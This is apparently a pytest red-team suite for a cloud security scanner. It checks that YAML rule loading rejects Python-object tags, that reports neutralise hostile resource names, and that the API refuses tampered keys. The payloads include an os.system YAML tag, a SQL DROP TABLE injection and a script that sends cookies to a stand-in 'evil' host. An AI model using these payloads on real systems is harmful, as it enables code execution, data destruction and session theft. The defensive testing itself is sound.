"""M2 red-team security suite probing injection, tampering, YAML abuse, and API auth."""

from __future__ import annotations

import json
import secrets
from datetime import UTC, datetime
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from cloudsentinel.api import create_app
from cloudsentinel.checks.yaml_engine import compile_yaml_rules_from_text
from cloudsentinel.core.exceptions import ConfigurationError
from cloudsentinel.core.models import (
    CheckMetadata,
    Confidence,
    Finding,
    FindingStatus,
    PostureScore,
    ProviderType,
    ResourceRef,
    ScanResult,
    Severity,
)
from cloudsentinel.reporting import HtmlReporter, MarkdownReporter, SarifReporter
from cloudsentinel.storage import SQLiteScanRepository


def test_red_team_yaml_deserialization_and_eval_gadgets_blocked() -> None:
    """YAML policy loader must never execute Python tags or eval expressions."""
    python_tag_payload = """
id: EVIL-01
title: !!python/object/apply:os.system ["echo pwned"]
service: s3
resource_type: aws_s3_bucket
category: security
severity: HIGH
rationale: evil
source_api: s3:GetBucketAcl
evidence_summary: evil
when:
  field: name
  equals: foo
"""
    with pytest.raises(ConfigurationError):
        compile_yaml_rules_from_text(python_tag_payload)


def test_red_team_hostile_account_metadata_survives_sqlite_reports_and_api(tmp_path: Path) -> None:
    """SQLite persistence, HTML/SARIF/MD reports, and /v1 API safely neutralize hostile data."""
    hostile = (
        "'; DROP TABLE scans; --|<script>fetch('//evil?c='+document.cookie)</script>"
        "\x1b[31m${aws_caller_identity.current.account_id}"
    )
    meta = CheckMetadata(
        id="CS-AWS-S3-002",
        title="S3 Bucket Default Server-Side Encryption Disabled",
        provider=ProviderType.AWS,
        service="s3",
        category="encryption",
        default_severity=Severity.MEDIUM,
        rationale="Encrypt at rest.",
    )
    finding = Finding(
        finding_id="csf-redteam00000001",
        check_id="CS-AWS-S3-002",
        title=f"Issue on {hostile}",
        resource=ResourceRef(
            uid="aws:123456789012:us-east-1:s3:red-bucket",
            provider=ProviderType.AWS,
            account_id="123456789012",
            region="us-east-1",
            service="s3",
            resource_type="aws_s3_bucket",
            native_id="red-bucket",
            name=hostile,
        ),
        severity=Severity.MEDIUM,
        confidence=Confidence.HIGH,
        status=FindingStatus.OPEN,
        metadata=meta,
    )
    now = datetime(2026, 12, 11, 12, 0, tzinfo=UTC)
    result = ScanResult(
        scan_id="scan-redteam-m2",
        scanner_version="0.2.0",
        provider=ProviderType.AWS,
        target_label="aws-123456789012",
        started_at=now,
        completed_at=now,
        resources_scanned=1,
        score=PostureScore(overall=80.0, grade="B"),
        findings=(finding,),
    )
    result = result.model_copy(update={"integrity_hash": result.compute_integrity_hash()})

    db_file = tmp_path / "redteam.db"
    repo = SQLiteScanRepository(db_file)
    repo.save_scan(result)
    loaded = repo.get_scan("scan-redteam-m2")
    assert loaded is not None
    # Account ID was redacted before hitting SQLite payload
    assert "123456789012" not in loaded.model_dump_json()

    html_out = HtmlReporter().render(loaded)
    assert "<script>" not in html_out
    assert "&lt;script&gt;" in html_out
    assert "123456789012" not in html_out

    md_out = MarkdownReporter().render(loaded)
    assert "<script>" not in md_out
    assert "\x1b[" not in md_out
    assert "\\|" in md_out

    sarif_raw = SarifReporter().render(loaded)
    sarif_doc = json.loads(sarif_raw)
    assert sarif_doc["runs"][0]["properties"]["scan_id"] == "scan-redteam-m2"

    # API auth tampering: blank key, whitespace Bearer, substring key must all return 401
    api_secret = secrets.token_hex(16)
    api = create_app(db_path=db_file, api_key=api_secret)
    client = TestClient(api)
    assert client.get("/v1/findings", headers={"X-API-Key": ""}).status_code == 401
    assert client.get("/v1/findings", headers={"Authorization": "Bearer "}).status_code == 401
    assert client.get("/v1/findings", headers={"X-API-Key": api_secret[:-1]}).status_code == 401

    ok = client.get("/v1/findings", headers={"X-API-Key": api_secret})
    assert ok.status_code == 200
    assert ok.json()["total"] == 1
